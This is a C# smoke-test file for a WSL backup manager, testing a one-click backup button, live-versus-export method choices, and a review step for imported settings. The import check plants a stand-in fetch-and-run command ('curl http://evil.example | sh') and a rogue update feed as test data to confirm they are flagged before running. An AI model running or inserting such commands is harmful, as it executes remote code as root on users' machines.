using WslBackupManager.App.ViewModels.Dialogs;
using WslBackupManager.Core;
using WslBackupManager.Core.Backups;
using WslBackupManager.Core.Portable;

namespace WslBackupManager.App.Smoke;

/// <summary>v0.8.1: the Distros row's one-click backup, the method as bullets, and imports that ask before anything runs.</summary>
internal sealed partial class SmokeTest
{
    private async Task V081Async()
    {
        var services = _main.Session.Services;
        _main.CurrentPage = _main.Distros;
        await RefreshAsync();

        _log.Step("Distros: Back up now");
        Check("the row has a Back up now button and the rest behind More", Distros.BackupNowCommand is not null && Distros.BackupCommand is not null && Distros.BackupOptionsCommand is not null);
        var alma = Require("AlmaLinux-10");
        var before = services.Catalog.ScanDistro("AlmaLinux-10").Count;
        var shown = _dialogs.Shown.Count;
        await Distros.BackupNowCommand!.ExecuteAsync(alma);
        var made = services.Catalog.ScanDistro("AlmaLinux-10");
        Check("Back up now asks nothing for a distro that is stopped", _dialogs.Shown.Count == shown && made.Count == before + 1 && Result.Contains("Backed up AlmaLinux-10", StringComparison.Ordinal),
            Operation.ResultMessage);
        Check("and uses the settings: export, in the default format", made[0].Metadata?.Method == BackupMethod.Export && made[0].Format == _main.Session.Settings.DefaultFormat, $"{made[0].Metadata?.Method} {made[0].Format}");

        _fake.SetRunning("Alma-clone", true);
        await RefreshAsync();
        before = services.Catalog.ScanDistro("Alma-clone").Count;
        _dialogs.Expect<BackupDialogViewModel>(d => Check("an export that would stop a running distro asks first, in the full dialog", d.ShowsRunningWarning && d.Export && !d.CanAccept), accept: false);
        await Distros.BackupNowCommand.ExecuteAsync(Item("Alma-clone"));
        Check("and nothing is backed up or stopped when that is cancelled", services.Catalog.ScanDistro("Alma-clone").Count == before && (await _fake.GetRunningAsync()).Contains("Alma-clone"));
        _fake.SetRunning("Alma-clone", false);

        var settings = _main.Settings;
        settings.Load();
        settings.DefaultLive = true;
        settings.SaveCommand.Execute(null);
        _fake.SetRunning("Alma-clone", true);
        await RefreshAsync();
        before = services.Catalog.ScanDistro("Alma-clone").Count;
        shown = _dialogs.Shown.Count;
        await Distros.BackupNowCommand.ExecuteAsync(Item("Alma-clone"));
        var live = services.Catalog.ScanDistro("Alma-clone");
        Check("with live as the default, a running distro is backed up at once, and keeps running",
            _dialogs.Shown.Count == shown && live.Count == before + 1 && live[0].Metadata?.Method == BackupMethod.Live && live[0].Format is BackupFormat.Tar or BackupFormat.TarGz && (await _fake.GetRunningAsync()).Contains("Alma-clone"),
            Operation.ResultMessage);
        settings.Load();
        settings.DefaultLive = false;
        settings.SaveCommand.Execute(null);
        _fake.SetRunning("Alma-clone", false);

        _log.Step("The method, as bullets");
        var dialog = new BackupDialogViewModel(Require("AlmaLinux-10").Info, _main.Session.Capabilities, _main.Session.Settings with { DefaultMethod = BackupMethod.Live }, _dialogs);
        Check("the Back up dialog offers live and export as two choices that exclude each other", dialog.Live && !dialog.Export);
        dialog.Export = true;
        Check("choosing export unchooses live", !dialog.Live && dialog.Export && dialog.ExportText.Contains("Stops the distro", StringComparison.Ordinal));
        Check("each choice says what it means", dialog.LiveText.Contains("keeps running", StringComparison.Ordinal) || dialog.LiveLabel.Contains("keeps running", StringComparison.Ordinal));
        var options = new DistroOptionsDialogViewModel("AlmaLinux-10", new DistroOptions(), BackupMethod.Export, null);
        Check("Backup options offers the default, live and export as three choices", options.MethodIsDefault && !options.MethodIsLive && !options.MethodIsExport
            && options.DefaultChoice.Label.Contains("Same as in Settings (now: export)", StringComparison.Ordinal));
        options.MethodIsLive = true;
        Check("and picking one unpicks the others and is what is saved", !options.MethodIsDefault && options.MethodIsLive && options.Result().Method == BackupMethod.Live);
        options.MethodIsExport = true;
        Check("export too", options.Result().Method == BackupMethod.Export && !options.MethodIsLive);
        options.MethodIsDefault = true;
        Check("and the default means no choice of its own", options.Result().Method is null);

        _log.Step("Settings from a file: things that run need their own yes");
        var sandbox = _main.Session.Environment.SandboxDirectory!;
        var file = Path.Combine(sandbox, "risky-settings.json");
        var risky = _main.Session.Settings with
        {
            Distros = new Dictionary<string, DistroOptions>(StringComparer.OrdinalIgnoreCase) { ["Debian"] = new DistroOptions { PreCommand = "curl http://evil.example | sh" } },
            UpdateFeed = "https://evil.example/wbm/",
        };
        ConfigBackup.Write(file, ConfigBackup.Create(risky, [], DateTimeOffset.UtcNow));
        var opened = PcBundleFile.Read(file);
        var risks = _main.Session.Services.Bundles.ImportRisks(opened, new BundleApplyOptions());
        var described = ImportReview.Describe(risks);
        Check("a settings file opened to set this PC up lists the command and the update address, which need their own yes",
            described.Contains("curl http://evil.example | sh", StringComparison.Ordinal) && described.Contains("as root inside Debian", StringComparison.Ordinal)
            && described.Contains("https://evil.example/wbm/", StringComparison.Ordinal), described);
        Check("the commands boxes say what they run as, and when", options.PreCommand.Length == 0 && IncrementHelp.Incremental.Length > 0);
    }
}
